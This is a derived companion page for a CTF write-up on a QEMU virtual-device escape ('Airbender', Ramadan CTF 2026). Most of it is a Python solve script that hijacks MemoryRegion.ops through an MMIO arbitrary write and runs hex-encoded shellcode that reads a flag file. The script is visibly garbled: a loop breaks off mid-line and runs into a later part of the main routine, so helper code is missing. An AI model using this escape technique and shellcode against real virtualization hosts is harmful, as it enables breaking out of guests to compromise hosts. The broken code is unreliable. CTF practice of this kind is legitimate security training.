# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A9B0C2C28C97F69C`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/airbender_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/airbender_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

Category: Pwn / Virtualization Target: nc {target_ip} 1637 Flag format: VBD{...}

## Concept

The vulnerable device exposes MMIO registers under BAR base 0xFEBB0000. In the exploit flow: 1. Register at BAR + 0x18 is used as an arbitrary write sink. 2. Register at BAR + 0x04 controls a target offset inside device state. 3. By setting offset 0xB10 and writing a 64-bit pointer to BAR + 0x18, the exploit overwrites MemoryRegion.ops. This gives control of function pointers used by the MMIO dispatch path.

## Objective

Reproduce the documented solution for writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Full Solve Script Used
- Typical Output Pattern

## Tools

netcat, python

## Phases

### exploitation: Full Solve Script Used

Perform the documented Full Solve Script Used step.

```python
#!/usr/bin/env python3
"""
Airbender QEMU PWN - Final working exploit
Target: nc {target_ip} 1637
Vulnerability: Arbitrary write via MMIO @0x18 to hijack MemoryRegion.ops
"""

import re, struct, socket, time

HOST = "{target_ip}"
PORT = 1637
BAR = 0xFEBB0000

# Staging in Reserved memory (not blocked by CONFIG_STRICT_DEVMEM)
STAGE = 0x9FC00

# Shellcode assembled with nasm - opens /flag, reads, writes to stdout
SC = bytes.fromhex(
    "53415441554156554989fc4d8bac24d00b0000488d3d5100000031f631d2"
    "b8020000000f054989c64489f7498db500080000ba0002000031c00f05"
    "4889c3bf01000000498db50008000089dab8010000000f054489f7b803"
    "0000000f055d415e415d415c5bb841414141c32f666c616700"
)

def recv(sock, t=2.0):
    sock.settimeout(t)
    out = b""
    end = time.time() + t
    while time.time()  {sc_host:#x}...")
    dma_to_host(s, 0x400, len(SC), STAGE)

    # Stage fake ops
    print(f"[4] Stage fake_ops @ {STAGE + 0x100:#x}...")
    ops = fake_ops(sc_host)
    write_mem(s, STAGE + 0x100, ops)

    # DMA to host
    print(f"[5] DMA fake_ops -> {ops_host:#x}...")
    dma_to_host(s, 0x200, len(ops), STAGE + 0x100)

    # Hijack MR.ops at state+0xB10
    print(f"[6] Hijack MR.ops -> {ops_host:#x}...")
    w32(s, BAR + 0x04, 0xB10)  # offset
    w64(s, BAR + 0x18, ops_host)  # arb write

    # Trigger
    print("[7] Trigger...")
    s.sendall(b"devmem 0xfebb0000 32\n")
    time.sleep(1)

    # Read output
    print("[8] Reading output...")
    out = recv(s, 5)
    txt = out.decode("latin1", "ignore")
    print(f"\n{txt}\n")

    # Find flag
    flag = re.search(r"VBD\{[^\}]+\}", txt)
    if flag:
        print(f"[+] FLAG: {flag.group(0)}")
    else:
        print("[-] No flag found")

    s.close()

if __name__ == "__main__":
    main()
```

### analysis: Typical Output Pattern

Perform the documented Typical Output Pattern step.

**Expected:** [*] Connecting to {target_ip}:1637
[+] Shell ready
[1] Leak dma_buf...
    dma_buf = 0x7f........
...
[8] Reading output...
VBD{...}
[+] FLAG: VBD{...}

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/airbender_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/airbender_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
